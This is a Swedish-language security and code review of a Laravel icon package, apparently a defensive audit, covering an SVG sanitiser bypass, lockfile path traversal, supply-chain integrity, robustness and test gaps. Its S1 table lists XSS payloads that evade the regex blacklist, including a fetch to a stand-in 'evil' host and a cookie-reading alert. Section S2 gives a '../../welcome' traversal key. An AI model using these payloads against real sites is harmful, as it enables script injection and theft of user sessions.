# Kodgranskning av onelegdev/glyph

Granskad 2026-12-15 mot `main` (908b798). Inga ändringar i koden: det här är bara en lista.

Allvarlighetsgrad: **Hög**, **Medel**, **Låg**. Fynd märkta *verifierat* är provkörda, de övriga är verifierade genom att läsa koden.

Utgångsläge: `composer test` är grönt. PHPStan nivå 7 ger 0 fel, Pint passerar, typtäckningen är 100 % och Pest kör 299 tester med 2283 assertions.

---

## 1. Säkerhet

### S1 · Hög · SVG-saneringen går att kringgå, så skript hamnar i genererade Blade-komponenter (*verifierat*)

`src/Targets/Drawing.php:28-37`

`Drawing::UNSAFE` är en svartlista med regex. Alla nio payloads nedan godtogs av `Drawing::parse()` och skulle skrivas in i `resources/views/flux/icon/*.blade.php`, alltså renderas på varje sida som visar ikonen:

| Payload | Varför den slinker igenom |
| --- | --- |
| `<path x-init="alert(document.cookie)">` | Alpine-direktiv körs i varje Livewire/Flux-app; bara `<x-`-**taggar** blockeras |
| `<path x-on:click="fetch('//evil')">` | samma sak |
| `<svg … x-init="alert(1)">` (på roten) | rotattribut följer med till den genererade `<svg>` |
| `<path wire:click="delete">` | ett Livewire-anrop när ikonen ligger i en komponent |
| `<path/onclick="alert(1)">` | regexen kräver `\s` före `on…`, men HTML godtar `/` |
| `<path d="M0 0"onclick="alert(1)">` | inget mellanslag efter citattecknet, och HTML godtar det |
| `<a href="javascript&#58;alert(1)">` | entiteter avkodas av webbläsaren och regexen ser dem inte |
| `<style>body{display:none}</style>` | CSS-injektion som kan ändra hela sidan |
| `<img/src/onerror=alert(1)>` | `<img>` bryter ut ur SVG-kontexten i HTML-parsern |

**Hotbild:** ett komprometterat npm-paket, en flyttad GitHub-tagg, `--ref` mot en gren eller fork, eller `--from` med SVG-filer från tredje part. Paketets egen docblock lovar att allt som "Blade eller en webbläsare skulle köra" stoppas.

**Förslag:** byt till en allowlist som parsar med `DOMDocument` eller `XMLReader`:
- Tillåtna element: `svg, g, path, circle, ellipse, line, polyline, polygon, rect, defs, clipPath, mask, linearGradient, radialGradient, stop, use, title, desc`.
- Tillåtna attribut: geometri- och presentationsattribut, `id` och `transform`.
- `href`/`xlink:href` bara mot `#lokala` id:n.
- Serialisera om från DOM i stället för att skriva källtexten vidare.

Behåll Blade-kontrollerna (`{{`, `@`, `<?`) som ett extra lager.

### S2 · Medel · Namn i lockfilen valideras inte, så `glyph:status --update` kan skriva över godtyckliga `.blade.php`

`src/Lockfile.php:37-47`, `src/Console/Commands/StatusCommand.php:220-263`, `src/Targets/FluxTarget.php:51-54`

`Lockfile::read()` godtar alla nycklar och alla `name`-värden. Ta till exempel en post med nyckeln `"../../welcome"` och `"name": "bell"`:
- `FluxTarget::path()` blir `resources/views/welcome.blade.php`.
- Filen finns, och digesten skiljer sig.
- `--update` skriver därför över vyn med ikonen.

`Classifier::hasFile()` validerar namnet, men `StatusCommand` gör det inte.

**Hotbild:** en pull request som ändrar `.glyph.lock.json` (en JSON-diff som sällan granskas noga).

**Förslag:**
- Validera nycklar och `name` mot NAME-regexen i `Lockfile::read()` och hoppa över ogiltiga poster.
- Låt `FluxTarget::path()` vägra namn som inte matchar, som ett andra skydd.

### S3 · Medel · GitHub-källor har ingen integritetskontroll, och taggar går att flytta

`src/Sources/GitHubSource.php:53-60, 64-80`

Lucide läses via tagg (`1.91.0`). För en release-ref returnerar `version()` taggen och inte commiten, så varken lockfilen eller cachens metadata märker om taggen pekas om. Commit-SHA:n finns redan i pax-headern (`commit()`), men den används bara för refs som inte är releaser.

**Förslag:**
- Spara alltid commit-SHA:n i cache-meta och i lockfilen.
- Varna eller vägra när en tagg visar sig peka på en annan commit än förra gången.
- Tillåt en SHA, eller `ref` + `commit`, i config för den som vill pinna hårt.

### S4 · Låg · npm-integriteten hoppas tyst över

`src/Sources/NpmSource.php:121-130`

Om `dist.integrity` saknas eller inte är `sha512-…` görs ingen kontroll alls. Registret anger också `dist.shasum` (sha1), som kan användas som reserv. Tarball-URL:en tas dessutom rakt ur registerdokumentet, utan krav på `https://`.

**Förslag:**
- Använd `shasum` som reserv.
- Vägra om varken `integrity` eller `shasum` finns.
- Kräv `https` för tarball-URL:en.

### S5 · Låg · En avbruten uppackning lämnar filer som senare används

`src/Sources/ArchiveSource.php:92-108, 141-157, 166-218`

`unpack()` skriver post för post och kastar mitt i loopen, till exempel vid en krock vid utplattning, en post som pekar utanför eller ett diskfel. Det som hann skrivas ligger kvar i cachen. När en GitHub-källa inte läses hel (`glyph:add lucide.bell`) svarar `has()` från katalogen först, så filer från ett avvisat eller halvt arkiv kan användas.

**Förslag:**
- Packa upp till en temporär katalog och `rename()` den på plats först när allt lyckats.
- Kör `Phar::unlinkArchive()` i en `finally` (se R6).

### S6 · Låg (härdning) · Strängar från config och CLI skrivs in i Blade och URL:er utan escape

- `src/Targets/FluxTarget.php:184`: `class` hamnar inuti `@php … @endphp`. Escapingen hanterar `'` och `\`, men ett `@endphp` i klassen avslutar blocket.
- `src/Targets/FluxTarget.php:302-309`: `notice` och versionen hamnar i `{{-- … --}}`, och ett `--}}` bryter ut.
- `src/Sources/GitHubSource.php:67, 92, 168`: `repo` och `--ref` interpoleras oescapade i URL:er. `#`, `?` och `..` i en ref ger konstiga anrop.

Config är betrodd PHP, så det här är härdning snarare än hål.

**Förslag:**
- Validera `class` mot tecken som förekommer i Tailwind-klasser.
- Vägra `--}}`, `{{` och `@` i `notice` och versionen.
- Validera `--ref` (`^[A-Za-z0-9._/-]+$`, utan `..`) och kör `rawurlencode` per segment.

### S7 · Låg · Sökläget i `glyph:add` hoppar över namnvalideringen

`src/Console/Commands/AddCommand.php:209-228`

Namn som anges på kommandoraden prövas mot `NAME`. Namn som väljs i `search()` kommer från filnamnen i arkivet och prövas inte. Filnamn saknar `/`, så det går inte att ta sig ut ur katalogen, men konstiga filnamn kan bli konstiga komponentnamn och lockfilsposter.

**Förslag:** filtrera `$set->names($source)` genom samma regex.

---

## 2. Robusthet och korrekthet

### R1 · Medel · `glyph:migrate` skriver inte atomiskt

`src/Console/Commands/MigrateCommand.php:202-240`

`apply()` gör allt i en följd: skriver ikoner, skriver om källfiler, raderar filer, sparar lockfilen och ändrar config. Ett fel halvvägs, som rättigheter eller full disk, lämnar ett halvmigrerat projekt. Git-kravet mildrar det, men `--force` tar bort det skyddsnätet.

**Förslag:**
- Skriv till temporära filer och `rename()` dem på plats.
- Fånga åtminstone felet och skriv ut vad som hann ändras.

### R2 · Medel · Icke-interaktivt godkänns migreringen automatiskt

`src/Console/Commands/MigrateCommand.php:104`

`confirm(..., default: true)` returnerar `true` med `-n` eller i CI, så planen godkänns utan att någon har sett den.

**Förslag:** kräv en uttrycklig flagga (`--yes`) när inmatningen inte är interaktiv, eller sätt `default: false`.

### R3 · Låg · `adopt()` tar inte hänsyn till cachad config

`src/Console/Commands/MigrateCommand.php:280-315`

`config/glyph.php` skrivs om, men om `config:cache` har körts ändras inte `glyph.set` förrän cachen byggs om. Metoden använder dessutom `file_get_contents`/`file_put_contents` i stället för det injicerade `Filesystem`.

**Förslag:**
- Varna när `$this->laravel->configurationIsCached()` är sant.
- Använd `Filesystem`.

### R4 · Låg · Git-kontrollen ser inte ignorerade filer

`src/Console/Commands/MigrateCommand.php:247-272`

`git status --porcelain` utan `--ignored` gör att en git-ignorerad ikonkatalog, eller en ignorerad vy, kan skrivas över eller raderas utan att det finns något att ångra med.

**Förslag:** ta med `--ignored=matching` och behandla träffar som ändringar som inte är committade.

### R5 · Låg · Ikonnamn i `glyph.map` valideras inte

`src/Mapping/Concept.php:85-98`

Ett felskrivet namn med mellanslag eller citattecken skrivs rakt in i användarens Blade-källa av `Rewriter`, och används även som sökväg mot källan.

**Förslag:** validera namnen i `Concept::cell()` mot NAME-regexen, med ett felmeddelande som pekar ut raden.

### R6 · Låg · Samtidiga körningar och städning av arkivet

`src/Sources/ArchiveSource.php:146-157`

- Två processer delar `{root}.tar.gz` och cachekatalogen, vilket är ett race.
- Om `unpack()` kastar körs aldrig `Phar::unlinkArchive()`. Arkivet ligger då kvar på disk och i PHP:s phar-cache under resten av processen.

**Förslag:**
- Ge arkivet ett unikt temporärt namn och lås med `flock`.
- Kör `unlinkArchive` i `finally`.

---

## 3. Prestanda

### P1 · Medel · Arkiv läses i sin helhet i minnet

`src/Sources/NpmSource.php:62-76`, `src/Sources/GitHubSource.php:64-76`

Kedjan är `$response->body()`, sedan `put()`, sedan `PharData` som läser filen igen. Det ger flera kopior i minnet, och det är därför `affordable()` behövs.

**Förslag:**
- Strömma till disk med `Http::sink($archive)`.
- Verifiera med `hash_file('sha512', …)`.

### P2 · Låg · Hela npm-packumentet hämtas

`src/Sources/NpmSource.php:89-95`

`registry.npmjs.org/{name}` returnerar metadata för alla versioner, vilket blir stort för paket med många releaser (Material Symbols, Tabler).

**Förslag:**
- Skicka `Accept: application/vnd.npm.install-v1+json` (förkortad metadata som innehåller `dist`).
- Eller hämta `/{name}/{version}` när en exakt version är pinnad.

### P3 · Låg · Manifesten avkodas flera gånger per körning

`src/Icons.php:33-40`, `src/GlyphServiceProvider.php:33`, `src/Scanning/Classifier.php:209-230`

Cirka 400 kB JSON läses och avkodas på tre ställen:
- i `Glyph::map()`, via `IconMap`-bindningen som byggs om vid varje resolve
- i `Classifier::manifests()`
- i `$sets->manifest($to)`

**Förslag:** memoisera manifesten per process, till exempel i en singleton-cache som `SetRepository` frågar.

---

## 4. Laravel-idiom och kodkvalitet

### Q1 · NAME-regexen finns i flera kopior

Den finns i `AddCommand::NAME`, `Scanner::NAME`, `Classifier::NAME`, `SetRepository::FILE_NAME` och i `adopt()`. Samla den på ett ställe, till exempel `IconName::isValid()`. Då blir S2, S5, S7 och R5 en rad var.

### Q2 · `text()`-hjälparen finns i tre kommandon

Den finns i `AddCommand`, `MigrateCommand` och `StatusCommand`. Flytta den till en trait under `Console/Commands/Concerns`.

### Q3 · `config()`-hjälparen anropas i domänklasser

Det gäller `SetRepository`, `FluxTarget`, `Icons` och providern. Injicera `Illuminate\Contracts\Config\Repository` i stället: klasserna blir testbara utan global state, och designen "läs om vid varje anrop" kan stå kvar.

### Q4 · Den globala facade-aliaset `Icons` kan krocka

`composer.json` registrerar aliaset automatiskt. Många appar har en egen `Icons`-klass, Blade-komponent eller enum. Överväg att ta bort det automatiska aliaset; facaden fungerar fortfarande via sin fullständiga klass.

**Åtgärdat:** paketet heter nu `onelegdev/glyph`, och facaden och aliaset heter `Glyph`.

### Q5 · Ingen rad i `php artisan about`

Lägg till `AboutCommand::add('Icons', …)` med set, target, sökväg, cache och pinnade versioner.

### Q6 · `FluxInternals::INLINE` är hårdkodad

Listan driver isär när Flux eller Flux Pro ändrar sina komponenter. Dokumentera vilken Flux-version den gäller för, eller håll den i kartan bredvid `used_by`.

---

## 5. Kompatibilitet och beroenden

### C1 · `composer-runtime-api` saknas som krav

`FluxInternals` använder `Composer\InstalledVersions`. Lägg till `"composer-runtime-api": "^2.2"` i `require`.

### C2 · Ingen `conflict` mot för gamla Flux-versioner

Genererade komponenter förutsätter Flux-direktivet `@blaze` och `Flux::classes()`. Med en äldre Flux renderas `@blaze(fold: true)` som synlig text.

**Förslag:** lägg till `"conflict": {"livewire/flux": "<2.22"}`, eller den version som införde `@blaze`.

### C3 · PHP 8.6 saknas i CI-matrisen

Matrisen testar 8.3–8.5. `^8.3` tillåter 8.6, som är den version som körs lokalt.

### C4 · Ingen `composer validate --strict` eller `composer audit` i CI

Båda är billiga steg att lägga till i `tests.yml`.

---

## 6. Tester

### T1 · Saneringstesterna täcker bara den enkla varianten av varje regel

`tests/Unit/DrawingTest.php:79-95`. Lägg in payloads från S1 i datasetet, plus en positiv lista över vad som ska godtas.

### T2 · Tester saknas för

- lockfilsnycklar med `..` (S2)
- en avbruten uppackning följd av en läsning av en enstaka fil (S5)
- `glyph:migrate -n` (R2)
- `adopt()` med cachad config (R3)
- en kartrad med ett ogiltigt namn (R5)

---

## 7. Utvecklarupplevelse och funktioner (nice-to-have)

### D1 · `glyph:scan --json` avslutar alltid med 0

För CI vore en `--fail-on-missing` användbar, eller en exitkod skild från 0 när ikoner saknas.

### D2 · Ingen token för GitHub-API:t

Stöd en valfri `GITHUB_TOKEN` för anrop mot `api.github.com`, som har en gräns på 60 anrop per timme utan autentisering.

### D3 · `glyph.paths` täcker inte `config/`

Standardvärdet är `resources/views` och `app`. Navigationsarrayer i `config/*.php` hittas därför inte. Dokumentera det, eller lägg till sökvägen.

---

## Prioriterad ordning

1. **S1**: allowlist-baserad SVG-sanering och tester (T1)
2. **S2**: validera lockfilen, och samla NAME-regexen (Q1)
3. **R2** och **R1**: ett säkrare `glyph:migrate`
4. **S3**, **S4** och **S5**: härda leveranskedjan
5. **P1** och **P2**: strömmad nedladdning och mindre metadata
6. Resten efter tycke
